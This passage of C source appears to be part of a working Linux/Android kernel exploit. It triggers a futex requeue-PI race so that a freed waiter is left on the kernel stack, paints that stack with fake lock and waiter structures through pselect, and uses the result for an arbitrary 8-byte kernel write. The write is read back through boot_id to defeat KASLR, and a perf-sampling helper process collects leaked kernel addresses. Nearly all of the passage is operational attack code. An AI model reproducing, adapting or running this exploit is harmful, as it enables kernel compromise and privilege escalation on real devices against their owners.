     * waiter -> waiter->lock = fake_lock -> the erase-write machinery.
     * NOTE (audit): sched/core.c rt_mutex_adjust_pi CAN also fire the
     * walk when prio changes cross the waiter-equal check.
     */
    if (mode == 2 || mode == 3) {
      pr_info("slide consumer walk firing (futex LOCK_PI timed 30ms)\n");
      fflush(stdout); fflush(stderr); fsync(STDOUT_FILENO); fsync(STDERR_FILENO);
      /* no window ioctls: RESET+ENABLE broke the always-on event */
      slide_bp_report("pre-walk");
      struct timespec ft = {.tv_sec = 0, .tv_nsec = 30 * 1000 * 1000};
      errno = 0;
      long fret = futex_op(&slide_f_pi_target, FUTEX_LOCK_PI, 0, &ft, NULL, 0);
      pr_info("slide consumer futex walk ret=%ld errno=%d\n", fret, errno);
      fflush(stdout); fflush(stderr); fsync(STDOUT_FILENO); fsync(STDERR_FILENO);
      usleep(120000); /* ensure a 50ms flush cycle captures the walk */
      fflush(stdout); fflush(stderr); fsync(STDOUT_FILENO); fsync(STDERR_FILENO);
      slide_bp_report("post-walk");
      if (fret == 0) {
        futex_op(&slide_f_pi_target, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
      }
    }
    atomic_store(&slide_consume_stop, 1);
    while (atomic_load(&slide_consume_go)) {
      __asm__ volatile("yield" ::: "memory");
    }
    return NULL;
  }
}

void *slide_waiter_thread(void *arg __attribute__((unused))) {
  int tid = (int)SYSCHK(syscall(SYS_gettid));
  atomic_store(&slide_waiter_tid, tid);
  pr_info("slide waiter tid=%d locking chain futex\n", tid);

  if (futex_op(&slide_f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_error("slide waiter lock chain errno=%d\n", errno);
    return NULL;
  }

  atomic_store(&slide_waiter_ready, 1);
  pr_info("slide waiter tid=%d ready\n", tid);
  while (!atomic_load(&slide_owner_started)) {
    usleep(1000);
  }

  struct timespec timeout;
  SYSCHK(clock_gettime(CLOCK_MONOTONIC, &timeout));
  timeout.tv_sec += SLIDE_WAIT_SECONDS;
#ifdef SLIDE_WAIT_NSEC
  {
    static long wake_ns = -1;
    if (wake_ns < 0) {
      const char *v = getenv("SLIDE_WAKE_NSEC");
      wake_ns = (v && *v) ? atol(v) : (long)SLIDE_WAIT_NSEC;
    }
    timeout.tv_nsec += wake_ns;
  }
  if (timeout.tv_nsec >= 1000000000L) {
    timeout.tv_sec += 1;
    timeout.tv_nsec -= 1000000000L;
  }
#endif

  atomic_store(&slide_waiter_waiting, 1);
  pr_info("slide waiter tid=%d entering WAIT_REQUEUE_PI\n", tid);
  errno = 0;
  long wait_ret = futex_op(&slide_f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout,
           &slide_f_pi_target, 0);
  pr_info("slide waiter tid=%d wait_requeue ret=%ld errno=%d\n",
          tid, wait_ret, errno);
  /* main now runs the pselect window (painting the freed PROXY waiter on
   * main's stack at T0+ms, while stale pointers are live). This thread
   * waits out the window, then does the unconditional chain unlock —
   * FUTEX_UNLOCK_PI walks the corrupted chain tree = the k40 write
   * trigger. */
  {
    for (int waited = 0; !atomic_load(&slide_route_done); waited++) {
      if (waited >= 120) {
        break;
      }
      usleep(1000);
    }
  }

  errno = 0;
  {
    long unlock_ret = futex_op(&slide_f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
    pr_info("slide waiter tid=%d unlock chain ret=%ld errno=%d\n",
            tid, unlock_ret, errno);
  }

  for (;;) {
    sleep(1);
  }
}

void *slide_owner_thread(void *arg __attribute__((unused))) {
  if (futex_op(&slide_f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_error("slide owner lock target errno=%d\n", errno);
    return NULL;
  }

  while (!atomic_load(&slide_waiter_ready)) {
    usleep(1000);
  }

  atomic_store(&slide_owner_started, 1);
  pr_info("slide owner started; locking chain (blocks)\n");
  futex_op(&slide_f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  pr_info("slide owner chain lock returned\n");

  for (;;) {
    sleep(1);
  }
}

int hex_value(char c) {
  if (c >= '0' && c <= '9') {
    return c - '0';
  }
  if (c >= 'a' && c <= 'f') {
    return c - 'a' + 10;
  }
  if (c >= 'A' && c <= 'F') {
    return c - 'A' + 10;
  }
  return -1;
}

uint64_t slide_read_stext(void) {
  char buf[64];
  unsigned char raw[16];
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    pr_warning("slide boot_id read denied errno=%d\n", errno);
    return 0;
  }

  ssize_t n = read(fd, buf, sizeof(buf) - 1);
  int saved_errno = errno;
  close(fd);
  if (n < 0) {
    pr_warning("slide boot_id read failed errno=%d\n", saved_errno);
    return 0;
  }
  buf[n] = 0;

  int nibble = -1;
  int out = 0;
  for (ssize_t i = 0; i < n && out < 16; i++) {
    int v = hex_value(buf[i]);
    if (v < 0) {
      continue;
    }
    if (nibble < 0) {
      nibble = v;
      continue;
    }
    raw[out++] = (unsigned char)((nibble << 4) | v);
    nibble = -1;
  }
  if (out != 16) {
    pr_warning("slide short boot_id parse out=%d n=%zd\n", out, n);
    return 0;
  }

  uint64_t leaked = 0;
  for (int i = 0; i < 8; i++) {
    leaked |= (uint64_t)raw[i] << (i * 8);
  }
  {
    extern uintptr_t pselect_custom_target;
    extern uintptr_t pselect_custom_value;
    extern int pselect_custom_shape;
    if (slide_direct_mode() && pselect_custom_target) {
      if ((uintptr_t)pselect_custom_target ==
          (uintptr_t)SLIDE_RANDOM_BOOT_ID_DATA) {
        uint64_t expected = (uint64_t)pselect_custom_value;
        if (leaked != expected) {
          pr_warning("slide DIRECT-WRITE NOT LANDED target=%016zx "
                     "expected=%016llx readback=%016llx shape=%d\n",
                     (size_t)pselect_custom_target,
                     (unsigned long long)expected,
                     (unsigned long long)leaked, pselect_custom_shape);
          return 0;
        }
        pr_success("slide DIRECT-WRITE VERIFIED target=%016zx "
                   "expected=%016llx readback=%016llx shape=%d\n",
                   (size_t)pselect_custom_target,
                   (unsigned long long)expected,
                   (unsigned long long)leaked, pselect_custom_shape);
        fflush(stdout); fflush(stderr);
        fsync(STDOUT_FILENO); fsync(STDERR_FILENO);
        return kaslr_done ? kaslr_base : (leaked ? leaked : 1);
      }
      pr_info("slide direct target=%016zx is not the boot_id alias; "
              "boot_id oracle cannot verify this write\n",
              (size_t)pselect_custom_target);
      return kaslr_done ? kaslr_base : 0;
    }
  }
  if ((leaked >> 48) != 0xffff) {
    pr_warning("slide bad leaked pointer=%016llx\n",
               (unsigned long long)leaked);
    return 0;
  }

  uint64_t off = p0_alias_image_offset(SLIDE_NFULNL_LOGGER);
  uint64_t stext = leaked - off;
  if (leaked == slide_w2_pi) {
    pr_success("slide WRITE VERIFIED: boot_id == &W2.pi_tree (%016llx) — "
               "arbitrary 8-byte kernel write proven\n",
               (unsigned long long)leaked);
  }
  if (kaslr_done) {
    /* slide came from KASLR_SLIDE env (perf-derived): the erase value is
     * a constant alias by design, so the alias math below is meaningless
     * for the slide — return the seeded base. */
    pr_success("slide boot_id marker=%016llx (using env-seeded base)\n",
               (unsigned long long)leaked);
    return kaslr_base;
  }
  pr_success("slide boot_id_leaked_nfulnl_logger pid=%d value=%016llx stext=%016llx\n",
             getpid(), (unsigned long long)leaked, (unsigned long long)stext);
  pr_success("slide boot_id-derived_stext pid=%d value=%016llx\n",
             getpid(), (unsigned long long)stext);
  return stext;
}
/* perf helper child: cross-process ring owner (the only model that has
 * ever delivered records on this kernel — perf/simpleperf always profile
 * from a different process than the target). Opens events on the parent
 * exploit's threads, owns the mmap rings, fsync's KIP lines to the
 * inherited log. Survives parent crash until reboot; fsync'd lines
 * survive the panic via F2FS. */
static void slide_perf_helper_child(pid_t parent) {
  /* we are a grandchild forked from the leak child: releasing every
   * inherited fd >2 is critical — holding the attempt pipe write-end
   * blocks the parent's read() forever (observed: exit=124, attempts
   * 2+ never ran, every helper-era run was effectively 1 attempt) */
  for (int fdi = 3; fdi < 1024; fdi++) close(fdi);
  static int tids[64];
  static int fds[32];
  static void *rings[32];
  static int armed_tids[64];
  int narmed_tids = 0;
  int nrings = 0;
  long period = 5000;
  {
    const char *v = getenv("SLIDE_KIP_PERIOD");
    if (v && *v) period = atol(v);
    if (period < 100) period = 100;
  }
  /* wait for the parent's threads to exist */
  char taskdir[64];
  snprintf(taskdir, sizeof(taskdir), "/proc/%d/task", (int)parent);
  for (int round = 0; round < 3000; round++) {
    int ntid = 0;
    DIR *d = opendir(taskdir);
    if (!d) {
      /* parent (leak child) is gone: nothing left to sample */
      _exit(0);
    }
    if (d) {
      struct dirent *de;
      while ((de = readdir(d)) && ntid < 64) {
        int t = atoi(de->d_name);
        if (t > 0) tids[ntid++] = t;
      }
      closedir(d);
    }
    if (ntid >= 4) { /* waiter+owner+consumer+main are up */
      for (int i = 0; i < ntid && nrings < 32; i++) {
        int fd = slide_open_sampler_simpleperf((unsigned long)period, tids[i]);
        if (fd < 0) continue;
        void *rg = mmap(NULL, (1 + SAMPLER_RING_PAGES) * 4096,
                        PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
        if (rg == MAP_FAILED) {
          close(fd);
          continue;
        }
        syscall(SYS_ioctl, fd, 0x2400 /* ENABLE */);
        fds[nrings] = fd;
        rings[nrings] = rg;
        nrings++;
        if (narmed_tids < 64) armed_tids[narmed_tids++] = tids[i];
      }
      break;
    }
    usleep(1000);
  }
  /* ALSO open per-cpu system-wide events (pid=-1, cpu=0..7) with the
   * simpleperf attr — its attach showed 8 event ids = 8 CPUs */
  {
    struct { int cpu; int fd; void *rg; } cpus[8];
    int ncpu = 0;
    for (int cpu = 0; cpu < 8 && ncpu < 8; cpu++) {
      struct perf_event_attr attr;
      memset(&attr, 0, sizeof(attr));
      attr.size = 112;
      attr.type = PERF_TYPE_HARDWARE;
      attr.config = 0;
      attr.sample_period = (unsigned long)period;
      attr.sample_type = 0x1c7;
      attr.read_format = 0x7;
      attr.inherit = 0;
      attr.exclude_user = 1;
      attr.exclude_kernel = 0;
      attr.exclude_hv = 1;
      attr.mmap = 1; attr.mmap2 = 1; attr.comm = 1; attr.mmap_data = 1;
      attr.sample_id_all = 1;
      attr.use_clockid = 1; attr.clockid = 1;
      attr.disabled = 0;
      errno = 0;
      int fd = (int)syscall(__NR_perf_event_open, &attr, -1, cpu, -1, 0);
      if (fd < 0) {
        pr_warning("slide perf-helper cpu%d open errno=%d\n", cpu, errno);
        continue;
      }
      void *rg = mmap(NULL, (1 + SAMPLER_RING_PAGES) * 4096,
                      PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
      if (rg == MAP_FAILED) {
        pr_warning("slide perf-helper cpu%d mmap errno=%d\n", cpu, errno);
        close(fd);
        continue;
      }
      syscall(SYS_ioctl, fd, 0x2400);
      if (nrings < 8) {
        fds[nrings] = fd;
        rings[nrings] = rg;
        nrings++;
        ncpu++;
      }
    }
    pr_info("slide perf-helper per-cpu armed=%d\n", ncpu);
  }
  pr_info("slide perf-helper rings=%d parent=%d\n", nrings, (int)parent);
  fflush(stdout); fsync(STDOUT_FILENO);
  char line[64];
  int scan_tick = 0;
  uint64_t last_headsum = 0;
  for (;;) {
    int wrote = 0;
    for (int r = 0; r < nrings; r++) {
      volatile uint64_t *headp = (volatile uint64_t *)((char *)rings[r] + 0x50);
      volatile uint64_t *tailp = (volatile uint64_t *)((char *)rings[r] + 0x58);
      uint64_t data_off = *(volatile uint64_t *)((char *)rings[r] + 0x60);
      if (!data_off || data_off > 0x100000) data_off = 4096;
      uint64_t mask = (SAMPLER_RING_PAGES * 4096) - 1;
      while (*tailp != *headp) {
        uint64_t tail = *tailp;
        if (tail > *headp) break;
        const unsigned char *rec = (unsigned char *)rings[r] + data_off + (tail & mask);
        unsigned size = *(unsigned short *)(rec + 6);
        if (size < 8 || (tail & mask) + size > (SAMPLER_RING_PAGES * 4096)) {
          *tailp = *headp;
          break;
        }
        unsigned type = *(unsigned *)(rec + 0);
        if (type == 9 && size >= 24) {
          uint64_t ip = *(uint64_t *)(rec + 8);
          int stid = *(int *)(rec + 16);
          if (ip > 0xffffff8000000000) {
            int n = snprintf(line, sizeof(line), "slide KIP tid=%d %016llx\n",
                             stid, (unsigned long long)ip);
            fwrite(line, 1, n, stdout);
            wrote++;
          }
        }
        *tailp = tail + size;
      }
    }
    if (wrote) {
      fflush(stdout);
      fsync(STDOUT_FILENO);
    }
    usleep(20000);
    /* re-scan ~every 500ms: the kernel-heavy pselect staller threads are
     * created per attempt, long after the initial enumeration — without
     * this their events never get rings and the sampler stays silent */
    if (++scan_tick >= 3) { /* 60ms: an entire attempt lasts ~250ms */
      scan_tick = 0;
      DIR *d = opendir(taskdir);
      if (!d) _exit(0);
      if (d) {
        struct dirent *de;
        while ((de = readdir(d))) {
          int t = atoi(de->d_name);
          if (t <= 0) continue;
          int seen = 0;
          for (int i = 0; i < narmed_tids; i++) {
            if (armed_tids[i] == t) { seen = 1; break; }
          }
          if (seen || nrings >= 32) continue;
          int fd = slide_open_sampler_simpleperf((unsigned long)period, t);
          if (fd < 0) continue;
          void *rg = mmap(NULL, (1 + SAMPLER_RING_PAGES) * 4096,
                          PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
          if (rg == MAP_FAILED) {
            close(fd);
            continue;
          }
          syscall(SYS_ioctl, fd, 0x2400 /* ENABLE */);
          fds[nrings] = fd;
          rings[nrings] = rg;
          nrings++;
          if (narmed_tids < 64) armed_tids[narmed_tids++] = t;
          {
            int n = snprintf(line, sizeof(line),
                             "slide perf-helper +ring tid=%d rings=%d\n",
                             t, nrings);
            fwrite(line, 1, n, stdout);
            fflush(stdout);
            fsync(STDOUT_FILENO);
          }
        }
        closedir(d);
      }
      /* head-movement oracle: proves whether ANY ring is receiving */
      {
        uint64_t headsum = 0;
        for (int r = 0; r < nrings; r++) {
          headsum += *(volatile uint64_t *)((char *)rings[r] + 0x50);
        }
        if (headsum != last_headsum) {
          int n = snprintf(line, sizeof(line),
                           "slide perf-helper headsum=%llu rings=%d\n",
                           (unsigned long long)headsum, nrings);
          fwrite(line, 1, n, stdout);
          fflush(stdout);
          fsync(STDOUT_FILENO);
          last_headsum = headsum;
        }
      }
    }
  }
  _exit(0);
}

uint64_t slide_child_leak_stext(void) {
  /* Direct-write mode is prepared in the PARENT before sendmsg().  The
   * skb data is copied into the kernel there; rewriting skb_buf here in the
   * child cannot change the already-reclaimed page, so only report what the
   * parent actually armed. */
  if (slide_direct_mode()) {
    extern uintptr_t pselect_custom_target;
    extern uintptr_t pselect_custom_value;
    extern int pselect_custom_shape;
    pr_info("slide direct payload inherited from parent page_base=%016zx "
            "target=%016zx value=%016zx shape=%d fake_lock=%016zx "
            "fake_w0=%016zx fake_task=%016zx\n",
            (size_t)page_base, (size_t)pselect_custom_target,
            (size_t)pselect_custom_value, pselect_custom_shape,
            (size_t)fake_lock, (size_t)fake_w0, (size_t)fake_task);
    fflush(stdout); fflush(stderr); fsync(STDOUT_FILENO); fsync(STDERR_FILENO);
  }
  {
    pid_t helper = fork();
    if (helper == 0) {
      slide_perf_helper_child(getppid());
      _exit(0);
    }
    pr_info("slide perf-helper pid=%d\n", (int)helper);
  }
  pthread_t waiter;
  pthread_t owner;
  pthread_t consumer;
  pthread_t bid_wd;
  pthread_t sampler;
  atomic_store(&slide_sampler_run, 1);
  SYSCHK(pthread_create(&bid_wd, NULL, slide_bootid_watchdog, NULL));
  SYSCHK(pthread_create(&sampler, NULL, slide_sampler_thread, NULL));
  SYSCHK(pthread_create(&waiter, NULL, slide_waiter_thread, NULL));
  SYSCHK(pthread_create(&owner, NULL, slide_owner_thread, NULL));
  SYSCHK(pthread_create(&consumer, NULL, slide_consumer_thread, NULL));

  while (!atomic_load(&slide_waiter_waiting) ||
         !atomic_load(&slide_owner_started)) {
    usleep(1000);
  }
  /* Let the owner's LOCK_PI(chain) actually BLOCK before firing: the
   * cycle must be fully formed so the requeue takes the EDEADLK
   * rollback = the CVE trigger. Early fire = ret=0 clean requeue,
   * no dangling waiter, nothing to exploit. */
  {
    static int settle_us = -1;
    if (settle_us < 0) {
      const char *v = getenv("SLIDE_SETTLE_USEC");
      settle_us = (v && *v) ? atoi(v) : 2000;
    }
    if (settle_us > 0) {
      usleep(settle_us);
    }
  }

  errno = 0;
  pr_info("slide main firing CMP_REQUEUE_PI\n");
  long requeue_ret = futex_op(&slide_f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1,
                              &slide_f_pi_target, 0);
  pr_info("slide main cmp_requeue ret=%ld errno=%d\n", requeue_ret, errno);

  /* main=pselect (the original route label): the requeue EDEADLK rollback
   * frees the PROXY waiter on THIS (main) thread's kernel stack. Main is
   * running here, so ITS pselect paints that stack while the stale
   * pointers are still live — the consumer walk during the window then
   * enters the page via waiter->lock=fake_lock and the fake-waiter erase
   * fires the write. (Painting the waiter thread's stack was always too
   * late: its cleanup runs before its own pselect.) */
  slide_pselect_stack_copy();
  atomic_store(&slide_route_done, 1);

  /* let the waiter's post-window chain unlock land before the readback */
  usleep(300000);

  for (int waited = 0; !atomic_load(&slide_route_done); waited++) {
    if (waited >= 120) {
      pr_error("slide route not done after 120s; aborting attempt\n");
      return 0;
    }
    sleep(1);
  }

  return slide_read_stext();
}

int slide_leak_kernel_base(void) {
  {
    /* Perf-derived slide (see tools/perf-slide): simpleperf kernel-space
     * sampling on this firmware (perf_event_paranoid=-1) yields live
     * kernel IPs; fingerprinting them against shipped.elf pins the KASLR
     * slide. Seed it here so text_addr() paints runtime-correct
     * constants (sched_class etc.) and S1's erase-write becomes a
     * verifiable marker instead of a slide source. */
    const char *sv = getenv("KASLR_SLIDE");
    if (sv && *sv) {
      unsigned long long slide = strtoull(sv, NULL, 0);
      if (slide > 0 && (slide & 0x1fffff) == 0) {
        kaslr_base = KIMAGE_TEXT_BASE + slide;
        kaslr_slide = slide;
        kaslr_done = 1;
        pr_success("slide pre-seeded from env: base=%016llx slide=%016llx\n",
                   (unsigned long long)kaslr_base, (unsigned long long)slide);
      } else {
        pr_warning("KASLR_SLIDE=%s invalid (must be nonzero, 2MB-aligned)\n", sv);
      }
    }
  }
  {
    /* kernelsnitch's futex-hash timing needs warm per-cpu caches; on a
     * fresh boot the leak misses and every attempt lands nowhere
     * (observed: ~35 attempts on cold boots = zero landings, while warm
     * boots crash on the first landed attempt). Fail fast instead. */
    const char *uv = getenv("SLIDE_UPTIME_MIN");
    if (uv && *uv) {
      double minup = atof(uv);
      double up = 0;
      int fd = open("/proc/uptime", O_RDONLY);
      if (fd >= 0) {
        char b[64];
        ssize_t n = read(fd, b, sizeof(b) - 1);
        close(fd);
        if (n > 0) {
          b[n] = 0;
          up = atof(b);
        }
      }
      if (up < minup) {
        pr_warning("slide uptime %.0fs < SLIDE_UPTIME_MIN %.0fs — "
                   "cold-boot kernelsnitch misses; skip\n", up, minup);
        return 0;
      }
    }
  }
  int max_attempts = SLIDE_MAX_ATTEMPTS;
  {
    const char *v = getenv("SLIDE_ATTEMPTS");
    if (v && *v) {
      int n = atoi(v);
      if (n >= 1 && n <= 100) {
        max_attempts = n;
      }
    }
  }
  for (int attempt = 1; attempt <= max_attempts; attempt++) {
    atomic_store(&slide_attempt_no, attempt);
    {
      char uptime_buf[64] = "unknown";
      int ufd = open("/proc/uptime", O_RDONLY);
      if (ufd >= 0) {
        ssize_t n2 = read(ufd, uptime_buf, sizeof(uptime_buf) - 1);
        if (n2 > 0) {
          uptime_buf[n2] = 0;
          char *p_nl = strchr(uptime_buf, '\n');
          if (p_nl) *p_nl = 0;
          char *p_cr = strchr(uptime_buf, '\r');
          if (p_cr) *p_cr = 0;
        }
        close(ufd);
      }
      int eff_delay = slide_effective_delay();
      pr_info("slide attempt %d/%d page_base=%016zx lock=%016zx w0=%016zx task=%016zx delay=%d uptime=%s\n",
              attempt, max_attempts, (size_t)page_base, (size_t)fake_lock, (size_t)fake_w0, (size_t)fake_task, eff_delay, uptime_buf);
      pr_info("slide attempt %d: fork+pipe enter (out_page logged by child)\n", attempt);
      fflush(stdout); fflush(stderr); fsync(STDOUT_FILENO); fsync(STDERR_FILENO);
    }
    /* Direct-write needs the custom FOPS payload in the kernel page before
     * the child is forked; the old SLIDE payload cannot be rewritten by the
     * child after sendmsg(). */
    page_base = prepare_good_kernel_page(
        slide_direct_mode() ? PAGE_PAYLOAD_FOPS : PAGE_PAYLOAD_SLIDE);
    if (!page_base || !fake_lock) {
      pr_warning("slide attempt %d skip page_base=%016zx lock=%016zx\n", attempt, (size_t)page_base, (size_t)fake_lock);
      fflush(stdout); fflush(stderr);
      continue;
    }

    int raw_fds[2];
    SYSCHK(pipe(raw_fds));
    int fds[2];
    fds[0] = SYSCHK(fcntl(raw_fds[0], F_DUPFD, SLIDE_PSELECT_NFDS + 128));
    fds[1] = SYSCHK(fcntl(raw_fds[1], F_DUPFD, SLIDE_PSELECT_NFDS + 129));
    SYSCHK(close(raw_fds[0]));
    SYSCHK(close(raw_fds[1]));

    pid_t child = SYSCHK(fork());
    if (child == 0) {
      SYSCHK(close(fds[0]));
      disable_rseq_for_thread();
      log_slide_child_context();
      uint64_t stext = slide_child_leak_stext();
      if (stext) {
        SYSCHK(write(fds[1], &stext, sizeof(stext)));
        _exit(0);
      }
      _exit(1);
    }

    SYSCHK(close(fds[1]));
    uint64_t stext = 0;
    ssize_t n = read(fds[0], &stext, sizeof(stext));
    SYSCHK(close(fds[0]));
    int status = 0;
    SYSCHK(waitpid(child, &status, 0));
    if (n != (ssize_t)sizeof(stext) || !WIFEXITED(status) ||
        WEXITSTATUS(status) != 0 || !stext) {
      pr_warning("slide attempt %d failed n=%zd status=%d\n",
                 attempt, n, status);
      continue;
    }

    if (slide_direct_mode()) {
      pr_success("slide-direct-write-ok pid=%d marker=%016llx attempt=%d\n",
                 getpid(), (unsigned long long)stext, attempt);
      fflush(stdout); fflush(stderr); fsync(STDOUT_FILENO); fsync(STDERR_FILENO);
      return 1;
    }
    kaslr_base = stext;
    kaslr_slide = kaslr_base - KIMAGE_TEXT_BASE;
    kaslr_done = 1;
    pr_success("slide-kaslr-ok pid=%d base=%016llx slide=%016llx\n",
               getpid(), (unsigned long long)kaslr_base,
               (unsigned long long)kaslr_slide);
    return 1;
  }

  return 0;
}
